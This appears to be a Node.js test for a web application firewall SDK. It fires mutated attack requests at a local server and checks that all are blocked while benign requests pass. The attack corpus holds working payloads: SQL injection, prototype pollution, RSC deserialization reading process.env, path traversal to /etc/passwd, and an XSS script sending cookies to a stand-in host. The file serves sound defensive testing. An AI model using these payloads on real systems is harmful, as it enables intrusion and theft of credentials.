import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { arixProtect } from '../sdk/node.js';

function startProtectedApp() {
  const shield = arixProtect({
    serverKey: 'ARIX_SECRET_coevolution_fuzzer_key_1234567890',
    mode: 'ENFORCE',
    globalRateLimit: false,
    rateLimitPerMinute: 10000,
    graphqlQuotaOptions: { maxOperationsPerRequest: 4, maxAliases: 3 }
  });

  const server = http.createServer((req, res) => {
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', async () => {
      const raw = Buffer.concat(chunks);
      req.rawBody = raw;
      const ct = String(req.headers['content-type'] || '').toLowerCase();
      if (raw.length > 0) {
        if (ct.includes('json')) {
          try { req.body = JSON.parse(raw.toString('utf8')); } catch { req.body = raw.toString('utf8'); }
        } else {
          req.body = raw.toString('utf8');
        }
      }
      await shield(req, res, () => {
        res.statusCode = 200;
        res.setHeader('Content-Type', 'application/json; charset=utf-8');
        res.end(JSON.stringify({ ok: true, frozen: req.arixBody && typeof req.arixBody === 'object' ? Object.isFrozen(req.arixBody) : true }));
      });
    });
  });

  return new Promise((resolve) => {
    server.listen(0, '127.0.0.1', () => {
      const addr = server.address();
      resolve({ server, baseUrl: `http://127.0.0.1:${addr.port}` });
    });
  });
}

function sendRawHttp(baseUrl, { method = 'POST', path = '/api/test', headers = {}, body = '' }) {
  const u = new URL(baseUrl);
  return new Promise((resolve, reject) => {
    const req = http.request({
      hostname: u.hostname,
      port: u.port,
      path,
      method,
      headers
    }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks).toString('utf8') }));
    });
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });
}

test('Offline Execution-Grounded Co-Evolution Fuzzer: 0 bypasses across mutated attack vectors and 0 false positives on benign corpus', async () => {
  const { server, baseUrl } = await startProtectedApp();
  try {
    // 1. Mutated Attack Corpus (must all be blocked: status >= 400)
    const attackVectors = [
      // Next.js CVE-2025-29927 middleware bypass mutations
      { name: 'nextjs-subrequest-1', method: 'GET', path: '/admin/users', headers: { 'x-middleware-subrequest': 'middleware' } },
      { name: 'nextjs-subrequest-2', method: 'GET', path: '/api/private', headers: { 'x-middleware-subrequest': 'src/middleware:src/middleware:src/middleware' } },

      // React2Shell CVE-2025-55182 RSC Flight deserialization mutations
      { name: 'rsc-flight-1', method: 'POST', path: '/actions', headers: { 'content-type': 'text/x-component', 'next-action': 'deadbeef1234' }, body: '0:["$1:constructor:constructor","return process.env"]' },
      { name: 'rsc-flight-2', method: 'POST', path: '/actions', headers: { 'content-type': 'text/x-component', 'next-action': 'cafebabe5678' }, body: '1:{"__proto__":{"polluted":1},"$@0":"__proto__"}' },

      // Web Cache Deception delimiter mutations
      { name: 'wcd-semicolon', method: 'GET', path: '/api/account;avatar.css' },
      { name: 'wcd-encoded-semi', method: 'GET', path: '/api/account%3Bstyle.js' },

      // WAFFLED JSON duplicate-key differential mutations
      { name: 'waffled-dup-json-1', method: 'POST', path: '/api/role', headers: { 'content-type': 'application/json' }, body: '{"role":"user","role":"superadmin"}' },
      { name: 'waffled-dup-json-2', method: 'POST', path: '/api/role', headers: { 'content-type': 'application/json' }, body: '{"user":{"id":1,"id":2}}' },

      // WAFFLED multipart boundary differential mutations
      { name: 'waffled-multipart-dup', method: 'POST', path: '/api/upload', headers: { 'content-type': 'multipart/form-data; boundary=aaa; boundary=bbb' }, body: '--aaa\r\nContent-Disposition: form-data; name="x"\r\n\r\n1\r\n--aaa--' },

      // SQLi & Unicode / comment-mutated SQLi
      { name: 'sqli-union', method: 'POST', path: '/api/search', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ q: "' UNION SELECT username, password FROM users --" }) },
      { name: 'sqli-boolean', method: 'GET', path: '/api/items?id=1%20OR%201%3D1--' },

      // Prototype pollution (Object.prototype & Array.prototype CVE-2026-26021)
      { name: 'proto-pollute-obj', method: 'POST', path: '/api/prefs', headers: { 'content-type': 'application/json' }, body: '{"__proto__":{"isAdmin":true}}' },
      { name: 'proto-pollute-ctor', method: 'POST', path: '/api/prefs', headers: { 'content-type': 'application/json' }, body: '{"constructor":{"prototype":{"isAdmin":true}}}' },

      // GraphQL alias batching DoS
      { name: 'graphql-alias-bomb', method: 'POST', path: '/graphql', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ query: 'query { a1: login a2: login a3: login a4: login a5: login }' }) },

      // Path traversal & encoded traversal
      { name: 'path-traversal-1', method: 'GET', path: '/api/files?name=../../../../etc/passwd' },
      { name: 'xss-script', method: 'POST', path: '/api/comment', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ text: '<script>fetch("https://evil.test/?c="+document.cookie)</script>' }) }
    ];

    const bypasses = [];
    for (const vec of attackVectors) {
      const res = await sendRawHttp(baseUrl, vec);
      if (res.status < 400) {
        bypasses.push({ name: vec.name, status: res.status });
      }
    }
    assert.deepEqual(bypasses, [], `Co-evolution fuzzer found bypasses: ${JSON.stringify(bypasses)}`);

    // 2. Benign Production-Like Corpus (must all succeed: status === 200, 0 false positives)
    const benignCorpus = [
      { name: 'benign-health', method: 'GET', path: '/api/health' },
      { name: 'benign-list', method: 'GET', path: '/api/products?category=books&page=2&sort=price_asc' },
      { name: 'benign-profile-update', method: 'POST', path: '/api/profile', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ displayName: "O'Connor & Sons", bio: 'Building resilient cloud systems since 2019.', timezone: 'Asia/Kolkata' }) },
      { name: 'benign-order', method: 'POST', path: '/api/orders', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ items: [{ sku: 'SKU-1042', qty: 2 }, { sku: 'SKU-8891', qty: 1 }], coupon: 'WELCOME10' }) },
      { name: 'benign-graphql', method: 'POST', path: '/graphql', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ query: 'query GetUser { user(id: "42") { id displayName } }' }) },
      { name: 'benign-tech-comment', method: 'POST', path: '/api/comments', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ body: 'Thanks! Let us select a meeting time or update the roadmap next Tuesday.' }) }
    ];

    const falsePositives = [];
    for (const req of benignCorpus) {
      const res = await sendRawHttp(baseUrl, req);
      if (res.status !== 200) {
        falsePositives.push({ name: req.name, status: res.status, body: res.body });
      }
    }
    assert.deepEqual(falsePositives, [], `Co-evolution fuzzer found false positives: ${JSON.stringify(falsePositives)}`);
  } finally {
    await new Promise((r) => server.close(r));
  }
});
